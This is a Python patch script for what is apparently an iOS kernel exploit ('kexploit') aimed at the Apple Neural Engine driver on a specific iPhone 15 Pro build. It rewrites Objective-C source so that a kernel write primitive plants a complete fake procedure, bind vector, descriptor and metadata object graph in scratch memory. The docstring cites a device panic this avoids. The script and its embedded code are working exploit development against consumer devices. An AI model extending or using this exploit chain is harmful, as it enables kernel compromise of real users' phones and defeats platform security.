#!/usr/bin/env python3
"""
ane-subtype7-4 incremental patch for iPhone16,1-24A446 (A17 Pro / H16 ANE).

Apply after clean 9965ac0 + patch_ane_sub7_2.py + patch_ane_sub7_3.py.

On-device panic evidence from ane-subtype7-3:
- Stage 1 and all old zero-redirect scratch writes passed. The first zero64
  load panicked in aned at AppleH16ANEInterface __text 0xfffffff008b63a88.
- x2/x21 were the scratch fake procedure. At the fault, x8/x9/far were the
  stale non-canonical value 0x0000216200000000.
- Exact-build disassembly shows the faulting `ldr x0, [x9]` consumes the
  second bind vector at fake procedure +0x160/+0x168. The old initialization
  only covered +0xd0..+0x110, so this is an uninitialized fake-object field,
  not a wrong zero target or KASLR address.

Fix:
- Move the fake procedure to scratch+0x24c0 and lay out a complete nonaliasing
  object graph through scratch+0x270f, immediately before the read post-object
  link at +0x2710:
    procedure [0x24c0,0x2630), two-slot vector [0x2630,0x2640),
    descriptor [0x2640,0x26b8), metadata [0x26b8,0x2710).
- Initialize procedure+0x160/+0x168 to that two-slot vector and put the same
  type-10 sentinel descriptor in both slots.
- descriptor+0x48 points to metadata; metadata+0x08=10 makes the exact-build
  helper at 0xfffffff008b9f860 return type 10, selecting the bounded skip path
  at 0xfffffff008b63a90..0xfffffff008b63a98 instead of a store-producing path.
- Publish procedure+0xa0=1 last so only one entry is walked. An empty vector
  is intentionally NOT used: the driver treats count>0 with an empty range as
  a brk #0x800 invariant failure.
- No target address, KASLR, PlanarMap plane, read relay, or bulk-session
  parameter is changed.
"""

import hashlib
import os
import sys

EXPECTED_INPUT_SHA = {
    "target_profile.m": "ceb79427515cd8c4bdedbffe3e0936183e964848e0c2c95ff2c9bf7b1dc2c81f",
    "krw.m": "9b599de6dbb84fc994c532407649d15be7b81e828e13bff6091518ca5ceaa268",
    "lara_terminus.m": "78691cc73fe5a29d4bcfc0938618ec8858d79a88dade187eb91160aaccd81579",
    "krw_api.m": "3f3b93cf10f2fd9325fd55eae2f2b67aa42d802705a020156cf17f63aca91fbf",
    "krw_internal.h": "8b456ee5a20980e2418ecb3375e6f9daac7fb94b596fdc565bd9d5588670deb4",
}


def sha256_bytes(data):
    return hashlib.sha256(data).hexdigest()


def replace_once(text, old, new, label):
    count = text.count(old)
    if count != 1:
        raise RuntimeError(f"{label}: expected exactly 1 match, found {count}")
    return text.replace(old, new, 1)


def patch_krw(text):
    text = replace_once(
        text,
        "// H18's native type-1 descriptors are required to reach the vulnerable map\n"
        "// classifier.  A second class-4 pair temporarily restores x19 from this tiny\n"
        "// scratch procedure, whose sole type-10 descriptor takes the no-output helper\n"
        "// path after the target has been cleared.  Keep it below the Duo read relay's\n"
        "// post-object link at +0x2710.\n"
        "static const uint64_t kZeroRedirectProcedureOffset = 0x2500ULL;\n"
        "static const uint64_t kZeroRedirectVectorOffset = 0x2620ULL;\n"
        "static const uint64_t kZeroRedirectDescriptorOffset = 0x2640ULL;",
        "// H18's native type-1 descriptors are required to reach the vulnerable map\n"
        "// classifier.  A second class-4 pair temporarily restores x19 from this\n"
        "// scratch procedure, whose type-10 descriptor takes the no-output helper\n"
        "// path after the target has been cleared.  H16 24A446 also walks a second\n"
        "// bind vector at procedure+0x160 and resolves descriptor+0x48->metadata\n"
        "// type +0x08.  Keep the complete object graph below the Duo read relay's\n"
        "// post-object link at +0x2710, with no aliases between procedure fields,\n"
        "// the vector, descriptor, or metadata.\n"
        "static const uint64_t kZeroRedirectProcedureOffset = 0x24c0ULL;\n"
        "static const uint64_t kZeroRedirectVectorOffset = 0x2630ULL;\n"
        "static const uint64_t kZeroRedirectDescriptorOffset = 0x2640ULL;\n"
        "static const uint64_t kZeroRedirectMetadataOffset = 0x26b8ULL;",
        "zero redirect constants",
    )

    old_function = """- (BOOL)prepareZeroRedirectScratchWithError:(NSError **)error {
    if (_profile->zeroMapCount != 2 || _zeroRedirectScratchReady) return YES;

    uint64_t procedure = 0;
    uint64_t vector = 0;
    uint64_t descriptor = 0;
    uint64_t scratchEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectProcedureOffset, &procedure) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectVectorOffset, &vector) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectDescriptorOffset, &descriptor) ||
        __builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        procedure + 0x110 > vector || vector + 8 > descriptor ||
        descriptor + 0x78 > scratchEnd ||
        descriptor + 0x78 > self.scratchAddress + 0x2710ULL) {
        return [self fail:@"zero redirect exceeds pinned H18 scratch"
                         code:23 error:error];
    }

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ZeroRedirectWrite;
    const ZeroRedirectWrite writes[] = {
        // populateAllIOBinds first snapshots and sorts the bind range at
        // +0xd0/+0xd8/+0xe0.  The redirected object lives in persistent
        // scratch rather than a freshly zeroed allocation, so publish an
        // explicit empty range before the driver sees it.  Without this,
        // 24A94425 followed a stale entry equal to `procedure`, then faulted
        // at descriptor->name (+0x68).
        {procedure + 0xd0, vector},
        {procedure + 0xd8, vector},
        {procedure + 0xe0, vector},
        {procedure + 0x100, vector},
        {procedure + 0x108, vector + sizeof(uint64_t)},
        {procedure + 0x110, vector + sizeof(uint64_t)},
        {vector, descriptor},
        // descriptor+0x32 is the 16-bit resource kind.  Type 10 maps to
        // helper selector zero, which returns without storing through x4.
        {descriptor + 0x30, 10ULL << 16},
    };
    const NSUInteger savedValueSlotMask = _maxWriteValueSlotMask;
    _maxWriteValueSlotMask = 1;
    BOOL prepared = YES;
    for (NSUInteger i = 0;
         i < sizeof(writes) / sizeof(writes[0]); ++i) {
        if (![self write64MaxAtAddress:writes[i].address
                                 value:writes[i].value
                                 error:error]) {
            prepared = NO;
            break;
        }
    }
    _maxWriteValueSlotMask = savedValueSlotMask;
    if (!prepared) return NO;

    _zeroRedirectScratchReady = YES;
    [self emit:[NSString stringWithFormat:
        @"H18_ZERO_REDIRECT READY procedure=%@ vector=%@ descriptor=%@",
        Hex64(procedure), Hex64(vector), Hex64(descriptor)]];
    return YES;
}"""

    new_function = """- (BOOL)prepareZeroRedirectScratchWithError:(NSError **)error {
    if (_profile->zeroMapCount != 2 || _zeroRedirectScratchReady) return YES;

    uint64_t procedure = 0;
    uint64_t vector = 0;
    uint64_t descriptor = 0;
    uint64_t metadata = 0;
    uint64_t scratchEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectProcedureOffset, &procedure) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectVectorOffset, &vector) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectDescriptorOffset, &descriptor) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectMetadataOffset, &metadata) ||
        __builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        procedure + 0x170 != vector ||
        vector + 2 * sizeof(uint64_t) != descriptor ||
        descriptor + 0x78 != metadata ||
        metadata + 0x58 != self.scratchAddress + 0x2710ULL ||
        metadata + 0x58 > scratchEnd) {
        return [self fail:@"zero redirect exceeds pinned H18 scratch"
                         code:23 error:error];
    }

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ZeroRedirectWrite;
    const ZeroRedirectWrite writes[] = {
        // populateAllIOBinds first snapshots and sorts the bind range at
        // +0xd0/+0xd8/+0xe0.  The redirected object lives in persistent
        // scratch rather than a freshly zeroed allocation, so publish an
        // explicit empty range before the driver sees it.
        {procedure + 0xd0, vector},
        {procedure + 0xd8, vector},
        {procedure + 0xe0, vector},
        {procedure + 0x100, vector},
        {procedure + 0x108, vector + sizeof(uint64_t)},
        {procedure + 0x110, vector + sizeof(uint64_t)},
        // 24A446 additionally validates procedure+0x160/+0x168.  Supply two
        // slots (matching the exact carrier's bounded sentinel geometry), not
        // an empty range: a nonzero count with an empty range reaches brk.
        {procedure + 0x160, vector},
        {procedure + 0x168, vector + 2 * sizeof(uint64_t)},
        {vector, descriptor},
        {vector + sizeof(uint64_t), descriptor},
        // descriptor+0x32 selects the original no-output helper.  The second
        // bind walk instead resolves descriptor+0x48 and metadata+0x08; type
        // 10 selects its bounded skip path before any store-producing helper.
        {descriptor + 0x30, 10ULL << 16},
        {descriptor + 0x38, 0},
        {descriptor + 0x48, metadata},
        {descriptor + 0x60, 0},
        {descriptor + 0x70, 0},
        {metadata + 0x08, 10},
        {metadata + 0x48, 0},
        {metadata + 0x50, 0},
        // Publish the one-entry walk only after the complete graph is ready.
        {procedure + 0xa0, 1},
    };
    const NSUInteger savedValueSlotMask = _maxWriteValueSlotMask;
    _maxWriteValueSlotMask = 1;
    BOOL prepared = YES;
    for (NSUInteger i = 0;
         i < sizeof(writes) / sizeof(writes[0]); ++i) {
        if (![self write64MaxAtAddress:writes[i].address
                                 value:writes[i].value
                                 error:error]) {
            prepared = NO;
            break;
        }
    }
    _maxWriteValueSlotMask = savedValueSlotMask;
    if (!prepared) return NO;

    _zeroRedirectScratchReady = YES;
    [self emit:[NSString stringWithFormat:
        @"H18_ZERO_REDIRECT READY procedure=%@ vector=%@ descriptor=%@ metadata=%@ second_bind=1 type=10",
        Hex64(procedure), Hex64(vector), Hex64(descriptor), Hex64(metadata)]];
    return YES;
}"""
    text = replace_once(text, old_function, new_function,
                        "complete zero redirect scratch graph")
    return text


def main():
    if len(sys.argv) != 2:
        print("usage: patch_ane_sub7_4.py <repo_root>", file=sys.stderr)
        sys.exit(2)
    root = sys.argv[1]
    sub = os.path.join(root, "lara", "kexploit", "terminus")

    raw = {}
    for name, expected in EXPECTED_INPUT_SHA.items():
        path = os.path.join(sub, name)
        data = open(path, "rb").read()
        got = sha256_bytes(data)
        if got != expected:
            raise RuntimeError(
                f"input SHA mismatch for {name}: got {got} expected {expected}")
        raw[name] = data.decode("utf-8")
        print(f"INPUT_OK {name} {got}")

    out = dict(raw)
    out["krw.m"] = patch_krw(raw["krw.m"])
    for name, content in out.items():
        data = content.encode("utf-8")
        open(os.path.join(sub, name), "wb").write(data)
        print(f"PATCHED_SHA {name} {sha256_bytes(data)} size={len(data)}")


if __name__ == "__main__":
    main()
